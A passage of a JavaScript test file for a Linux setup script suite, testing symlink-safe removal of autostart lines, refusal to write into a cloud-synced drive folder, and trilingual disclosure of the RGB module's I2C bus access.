            // (made only to be refused: it would sit in the other drive and be sent to the cloud)
            assert.ok(!fs.existsSync(path.join(d, "full")), "left behind");
        }
        assert.match(runMod("gdrive", { GDRIVE_DIR: "/srv/g" }), /--account gdrive folder \/srv\/g;/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// sell audit 6.159.10 F-R2-15: a login line dropped by "grep -v … > f.new && mv": with no line left grep
// failed — f.new stayed, the line too; and mv put a plain file where a link was (into the user's own
// dotfiles). The file a link points at is rewritten now, the link kept, a copy put aside first.
test("onedrive / autostart: login lines dropped through a link, the last one too", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-od-"));
    try {
        const real = path.join(d, "dots/autostart.local.kdl"), as = path.join(d, ".config/niri/cfg/autostart.local.kdl");
        fs.mkdirSync(path.dirname(real), { recursive: true }); fs.mkdirSync(path.dirname(as), { recursive: true });
        fs.writeFileSync(real, 'spawn-sh-at-startup "exec onedrivegui" // onedrivegui\n');
        fs.symlinkSync(real, as);
        const bin = path.join(d, "bin"); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(bin, "systemctl"), "#!/bin/sh\nexit 1\n", { mode: 0o755 });
        const sh = (cmd) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/76-onedrive.sh"; ${cmd}`],
            { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, DOT_DRY: "0", BACKUP: path.join(d, "bak") } });
        let r = sh("onedrive_old_off");
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.ok(fs.lstatSync(as).isSymbolicLink(), "the link is gone");
        assert.equal(fs.readFileSync(real, "utf8"), "");
        assert.deepEqual(fs.readdirSync(path.dirname(real)), ["autostart.local.kdl"]);
        assert.equal(fs.readFileSync(path.join(d, "bak/edit/.config/niri/cfg/autostart.local.kdl"), "utf8"), 'spawn-sh-at-startup "exec onedrivegui" // onedrivegui\n');
        r = sh('autostart_add steam "exec steam -silent"');
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.ok(fs.lstatSync(as).isSymbolicLink(), "autostart_add: the link is gone");
        assert.match(fs.readFileSync(real, "utf8"), /exec steam -silent" \/\/ steam\n$/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// audit 11 R2#9: the RGB module lets every program of the logged-in user read / write the raw I2C / SMBus
// buses (i2c-dev at every boot + OpenRGB's uaccess udev rules) and said nothing of it — its detail says so
// now, in the three languages, and so does the README
test("56-rgb: its description says what I2C access it gives", () => {
    const src = fs.readFileSync(path.join(root, "modules", "56-rgb.sh"), "utf8");
    assert.match(src, /^# detail: [^\n]*đọc \/ ghi được bus I2C/m);
    assert.match(src, /^# detail\[en\]: [^\n]*read \/ write the I2C/m);
    assert.match(src, /^# detail\[zh\]: [^\n]*读写 I2C/m);
    for (const [f, re] of [["README.md", /đọc \/ ghi được bus I2C/], ["README.En.md", /read \/ write the I2C/], ["README.Zh.md", /读写 I2C/]])
        assert.match(fs.readFileSync(path.join(root, f), "utf8"), re, f);
});
